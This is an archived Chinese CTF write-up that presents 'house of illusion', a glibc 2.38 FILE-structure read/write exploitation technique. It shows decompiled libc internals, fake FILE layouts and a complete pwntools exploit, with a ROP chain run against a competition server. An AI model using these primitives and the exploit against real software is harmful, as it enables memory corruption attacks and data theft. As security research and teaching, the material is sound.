---
title: house_of_illusion -- new read/write primitive
author: enllus1on
blog_name: enllus1on's blog
blog_url: https://enllus1on.github.io/
source_url: https://enllus1on.github.io/2024/01/22/new-read-write-primitive-in-glibc-2-38
published_at: '2024-01-22'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Hexo
- NexT
summary: 通过春秋杯的houseofSome做题过程中发现的新读写原语(与出题人交流发现这条write primitive已经有研究了，但是笔者的read primitive确实是新的，暂且把这种组合利用称为house of illusion)
license: 版权归原作者所有
content_hash: sha256:9009cb4d34c606f573c2924f4255492346b873fd3aac87db8eefedb5d8351136
---

> **原文标题**：house_of_illusion -- new read/write primitive
> **作者 / 博客**：enllus1on（[enllus1on's blog](https://enllus1on.github.io/)）
> **原文链接**：<https://enllus1on.github.io/2024/01/22/new-read-write-primitive-in-glibc-2-38>
> **发布日期**：2024-01-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

通过春秋杯的`houseofSome`做题过程中发现的新读写原语(与出题人交流发现这条`write primitive`已经有研究了，但是笔者的`read primitive`确实是新的，暂且把这种组合利用称为`house of illusion`)

这题使用了`patch`过的`glibc-2.38`，`_wide_data`加入了`_vtable_check`，`house_of_apple2`系列就都失效了，想要打`io`，我们必须用原有的`vtable`函数来实现 写或读原语，劫持`_IO_list_all`是必要的。

这题只能泄露`libc`地址，并且只能将一个字节写成`\x00`，我们发现`fopen`会将打开的`dev`插入`_IO_list_all`，并且`dev`的地址是堆地址，就可以通过覆写`_IO_list_all`低地址，劫持到可控的堆地址，接下来就是实现`read/write primitive`

# write primitive

原先打`io`利用的:

```c++
vtable->__overflow((FILE *)chain, -1)
```

也就是调用了`_IO_new_file_overflow`，在这个函数中存在：

```c++
if ( ch_0 == -1 )
{
  return IO_new_do_write(f, f->_IO_write_base, f->_IO_write_ptr - f->_IO_write_base);
}
```

```c++
int __fastcall _IO_new_do_write(FILE_0 *fp, const char *data, size_t to_do)
{
  if ( !to_do )
    return 0;
  if ( to_do == new_do_write(fp, data, to_do) )
    return 0;
  return -1;
}
```

`new_do_write`可以调用`_vtables + 0x78`的函数，也就是`_IO_new_file_write`

```c++
size_t __fastcall new_do_write(FILE_0 *fp, const char *data, size_t to_do)
{
  __int64 v5; // r12
  __int64 v6; // rax
  size_t v7; // r12
  unsigned __int16 cur_column; // di
  char *IO_buf_base; // rax
  __int64 v11; // r12
  __off64_t v12; // rax

  if ( (fp->_flags & 0x1000) != 0 )
  {
    fp->_offset = -1LL;
  }
  else if ( fp->_IO_read_end != fp->_IO_write_base )
  {
    v11 = *(_QWORD *)&fp[1]._flags;
    if ( (unsigned __int64)(v11 - (_QWORD)_io_vtables) > 0x92F )
      IO_vtable_check();
    v12 = (*(__int64 (__fastcall **)(FILE_0 *, signed __int64, __int64))(v11 + 0x80))(
            fp,
            fp->_IO_write_base - fp->_IO_read_end,
            1LL);
    if ( v12 == -1 )
      return 0LL;
    fp->_offset = v12;
  }
  v5 = *(_QWORD *)&fp[1]._flags;
  if ( (unsigned __int64)(v5 - (_QWORD)_io_vtables) > 0x92F )
    IO_vtable_check();
  v6 = (*(__int64 (__fastcall **)(FILE_0 *, const char *, size_t))(v5 + 0x78))(fp, data, to_do);
  v7 = v6;
  cur_column = fp->_cur_column;
  if ( cur_column && v6 )
    fp->_cur_column = _GI__IO_adjust_column(cur_column - 1, data, v6) + 1;
  IO_buf_base = fp->_IO_buf_base;
  fp->_IO_read_base = IO_buf_base;
  fp->_IO_read_ptr = IO_buf_base;
  fp->_IO_read_end = IO_buf_base;
  fp->_IO_write_ptr = IO_buf_base;
  fp->_IO_write_base = IO_buf_base;
  if ( fp->_mode > 0 || (fp->_flags & 0x202) == 0 )
    IO_buf_base = fp->_IO_buf_end;
  fp->_IO_write_end = IO_buf_base;
  return v7;
}
```

`_IO_new_file_write`就实现了真正的`write`

```c++
ssize_t __fastcall IO_new_file_write(FILE_0 *f, const void *data, ssize_t n)
{
  signed __int64 v5; // rbx
  ssize_t v6; // rax
  ssize_t result; // rax
  __off64_t offset; // rdx

  v5 = n;
  while ( v5 > 0 )
  {
    if ( (f->_flags2 & 2) != 0 )
      v6 = _GI___write_nocancel(f->_fileno, data, v5);
    else
      v6 = _GI___libc_write(f->_fileno, data, v5);
    if ( v6 < 0 )
    {
      f->_flags |= 0x20u;
      break;
    }
    v5 -= v6;
    data = (char *)data + v6;
  }
  result = n - v5;
  offset = f->_offset;
  if ( offset >= 0 )
    f->_offset = result + offset;
  return result;
}
```

从而可以构造`write primitive`

```python
fake_io_write = fit({
    0x00: 0x8000 | 0x800 | 0x1000, #_flags
    0x20: write_addr, #_IO_write_base
    0x28: write_addr + len, #_IO_write_ptr
    0x68: next_FILE, #_chain
    0x70: 1, # _fileno
    0xc0: 0, #_modes
    0xd8: _IO_file_jumps, #_vtables
}, filler=b'\x00')
```

# read primitive

`read primitive`需要知道`_IO_file_jumps`长啥样

```c++
00:0000│  0x7ffff7dbe450 (_IO_file_jumps) ◂— 0x0
01:0008│  0x7ffff7dbe458 (_IO_file_jumps+8) ◂— 0x0
02:0010│  0x7ffff7dbe460 (_IO_file_jumps+16) —▸ 0x7ffff7c78739 (__SI_IO_new_file_finish_3) ◂— endbr64 <-
03:0018│  0x7ffff7dbe468 (_IO_file_jumps+24) —▸ 0x7ffff7c791c3 (__SI_IO_new_file_overflow_8) ◂— endbr64  <-
04:0020│  0x7ffff7dbe470 (_IO_file_jumps+32) —▸ 0x7ffff7c78df2 (__SI_IO_new_file_underflow_10) ◂— endbr64
05:0028│  0x7ffff7dbe478 (_IO_file_jumps+40) —▸ 0x7ffff7c7ae8f (_IO_default_uflow) ◂— endbr64
06:0030│  0x7ffff7dbe480 (_IO_file_jumps+48) —▸ 0x7ffff7c7bc72 (_IO_default_pbackfail) ◂— endbr64
07:0038│  0x7ffff7dbe488 (_IO_file_jumps+56) —▸ 0x7ffff7c79b8f (__SI_IO_new_file_xsputn_12) ◂— endbr64
08:0040│  0x7ffff7dbe490 (_IO_file_jumps+64) —▸ 0x7ffff7c79d53 (__GI__IO_file_xsgetn) ◂— endbr64
09:0048│  0x7ffff7dbe498 (_IO_file_jumps+72) —▸ 0x7ffff7c794d7 (__SI_IO_new_file_seekoff_9) ◂— endbr64
0a:0050│  0x7ffff7dbe4a0 (_IO_file_jumps+80) —▸ 0x7ffff7c7b18d (_IO_default_seekpos) ◂— endbr64
0b:0058│  0x7ffff7dbe4a8 (_IO_file_jumps+88) —▸ 0x7ffff7c78d38 (__SI_IO_new_file_setbuf_6) ◂— endbr64
0c:0060│  0x7ffff7dbe4b0 (_IO_file_jumps+96) —▸ 0x7ffff7c7939a (__SI_IO_new_file_sync_7) ◂— endbr64
0d:0068│  0x7ffff7dbe4b8 (_IO_file_jumps+104) —▸ 0x7ffff7c6c7d3 (_IO_file_doallocate) ◂— endbr64
0e:0070│  0x7ffff7dbe4c0 (_IO_file_jumps+112) —▸ 0x7ffff7c79a75 (_IO_file_read) ◂— endbr64 <-
0f:0078│  0x7ffff7dbe4c8 (_IO_file_jumps+120) —▸ 0x7ffff7c79b0b (__SI_IO_new_file_write_11) ◂— endbr64 <-
10:0080│  0x7ffff7dbe4d0 (_IO_file_jumps+128) —▸ 0x7ffff7c79a9a (_IO_file_seek) ◂— endbr64
11:0088│  0x7ffff7dbe4d8 (_IO_file_jumps+136) —▸ 0x7ffff7c79af6 (_IO_file_close) ◂— endbr64
12:0090│  0x7ffff7dbe4e0 (_IO_file_jumps+144) —▸ 0x7ffff7c79aaf (_IO_file_stat) ◂— endbr64
13:0098│  0x7ffff7dbe4e8 (_IO_file_jumps+152) —▸ 0x7ffff7c7bdd2 (_IO_default_showmanyc) ◂— endbr64
```

在`write primitive`中我们调用了`_IO_new_file_overflow`和其中的`_IO_new_file_write`，对应偏移`0x18`和`0x78`

在`read primitive`中我们通过将`_vtables`减去`0x8`，也就能调用`_IO_new_file_finish`

```c++
void __fastcall IO_new_file_finish(FILE_0 *fp, int dummy)
{
  __int64 v2; // rbp

  if ( fp->_fileno != -1 )
  {
    if ( fp->_mode <= 0 )
      IO_new_do_write(fp, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base);
    else
      _GI__IO_wdo_write(
        fp,
        fp->_wide_data->_IO_write_base,
        fp->_wide_data->_IO_write_ptr - fp->_wide_data->_IO_write_base);
    if ( (fp->_flags & 0x40) == 0 )
    {
      v2 = *(_QWORD *)&fp[1]._flags;
      if ( (unsigned __int64)(v2 - (_QWORD)_io_vtables) > 0x92F )
        IO_vtable_check();
      (*(void (__fastcall **)(FILE_0 *))(v2 + 0x88))(fp);
    }
  }
  _GI__IO_default_finish(fp, 0);
}
```

恰巧里面刚好也有`_IO_new_do_write`，由于它是通过`_vtables + 0x78`调用函数，所以实际调用`_IO_file_read`

```c++
ssize_t __fastcall _GI__IO_file_read(FILE_0 *fp, void *buf, ssize_t size)
{
  if ( (fp->_flags2 & 2) != 0 )
    return _GI___read_nocancel(fp->_fileno, buf, size);
  else
    return _GI___libc_read(fp->_fileno, buf, size);
}
```

从而能得出`read primitive`：

```python
fake_io_read = fit({
    0x00: 0x8000 | 0x40 | 0x1000, #_flags
    0x20: read_addr, #_IO_write_base
    0x28: read_addr + len, #_IO_write_ptr
    0x68: next_FILE, #_chain
    0x70: 0, # _fileno
    0xc0: 0, #_modes
    0xd8: _IO_file_jumps - 0x8, #_vtables
}, filler=b'\x00')
```

# conclude

笔者的这两个`primitive`，需要leak `libc`地址、劫持`_IO_list_all`，触发`IO`流。

可以通过读原语，将第一个`fake FILE`的`_chain`指向要写入的`libc`地址，再向指向`libc`地址写入一连串`linked`的`fake FILE`，这样可以在`_IO_flush_all`完成后续多次利用。

且读和写的地址和长度都由`_IO_write_base`和`_IO_write_ptr - _IO_write_base`计算得到，实现非常方便。

# exp

```python
from pwn import *
context.update(os = 'linux',arch = 'amd64')
context.log_level = 'debug'
binary = './houseofsome'
elf = ELF(binary)
DEBUG = 0
if DEBUG:
    libc = elf.libc
    p = process(binary)
else:
    libc = ELF('./libc.so.6')
    host = '39.106.48.123'
    port = '27653'
    p = remote(host,port)

def pwn():
    p.sendlineafter(b"> ", b'-')
    p.recvuntil(b"invalid option ")
    libc.address = int(p.recvuntil(b'.\n', drop=True), 10) - libc.sym["_IO_2_1_stdout_"]
    _IO_list_all = libc.sym["_IO_list_all"]
    _IO_file_jumps = libc.sym["_IO_file_jumps"]
    __free_hook = libc.sym["__free_hook"]
    info("libc: {}".format(hex(libc.address)))

    p.sendlineafter(b"> ", b'1')
    p.sendlineafter(b"size> ", str(0x1048-1).encode())
    p.recvuntil(b"name> ")

    fake_io_read = fit({
        0xf60: 0x8000 | 0x40 | 0x1000, #_flags
        0xf60+0x20: 0x114514000, #_IO_write_base
        0xf60+0x28: 0x114514000 + 0x500, #_IO_write_ptr
        0xf60+0x68: 0x114514000, #_chain
        0xf60+0x70: 0, # _fileno
        # 0xf60+0x88: libc.address + 0x2218f0
        0xf60+0xc0: 0, #_modes
        0xf60+0xd8: _IO_file_jumps - 0x8, #_vtables
    }, filler=b'\x00')

    p.sendline(fake_io_read)

    # open dev
    p.sendlineafter(b"> ", b'2')
    p.sendlineafter(b"> ", b'2')

    # trigger
    p.sendlineafter(b"> ", b'3')
    p.sendlineafter(b"offset> ", str(_IO_list_all - 0x114514000).encode())
    p.sendlineafter(b"length> ", b'1')

    p.sendlineafter(b"> ", b'5')

    pay = b""
    fake_io_write = fit({
        0x00: 0x8000 | 0x800 | 0x1000, #_flags
        0x20: libc.sym["environ"], #_IO_write_base
        0x28: libc.sym["environ"] + 8, #_IO_write_ptr
        0x68: 0x114514000 + 0x100, #_chain
        0x70: 1, # _fileno
        # 0xf60+0x88: libc.address + 0x2218f0
        0xc0: 0, #_modes
        0xd8: _IO_file_jumps, #_vtables
    }, filler=b'\x00')
    pay = fake_io_write.ljust(0x100, b'\x00')

    fake_io_read = fit({
        0x00: 0x8000 | 0x40 | 0x1000, #_flags
        0x20: 0x114514000 + 0x200, #_IO_write_base
        0x28: 0x114514000 + 0x500, #_IO_write_ptr
        0x68: 0x114514000 + 0x200, #_chain
        0x70: 0, # _fileno
        # 0xf60+0x88: libc.address + 0x2218f0
        0xc0: 0, #_modes
        0xd8: _IO_file_jumps - 0x8, #_vtables
    }, filler=b'\x00')
    pay += fake_io_read.ljust(0x100, b'\x00')

    sleep(0.3)
    p.send(pay)

    stack = u64(p.recvn(8))
    target = stack - 0x230
    info("stack: {}".format(hex(stack)))

    fake_io_read = fit({
        0x00: 0x8000 | 0x40 | 0x1000, #_flags
        0x20: target, #_IO_write_base
        0x28: target + 0x200, #_IO_write_ptr
        0x68: 0, #_chain
        0x70: 0, # _fileno
        # 0xf60+0x88: libc.address + 0x2218f0
        0xc0: 0, #_modes
        0xd8: _IO_file_jumps - 0x8, #_vtables
    }, filler=b'\x00')
    sleep(0.3)
    # gdb.attach(p, "b _IO_new_file_finish")
    p.send(fake_io_read)

    pop_rdi_ret = libc.address + 0x0000000000028839
    pop_rsi_ret = libc.address + 0x0000000000028b65
    pop_rdx_ret = libc.address + 0x0000000000096272
    pop_rax_ret = libc.address + 0x00000000000b8177
    syscall_ret = libc.address + 0x000000000007d959

    rop = flat([
        pop_rax_ret, 2,
        pop_rdi_ret, target + 0xa8,
        pop_rsi_ret, 0,
        syscall_ret,

        pop_rax_ret, 0,
        pop_rdi_ret, 4,
        pop_rsi_ret, target + 0x150,
        pop_rdx_ret, 0x30,
        syscall_ret,

        pop_rax_ret, 1,
        pop_rdi_ret, 1,
        syscall_ret,
        "flag\x00\x00\x00\x00"
    ])
    sleep(0.3)
    # pause()
    p.send(rop)

    p.interactive()
pwn()
```
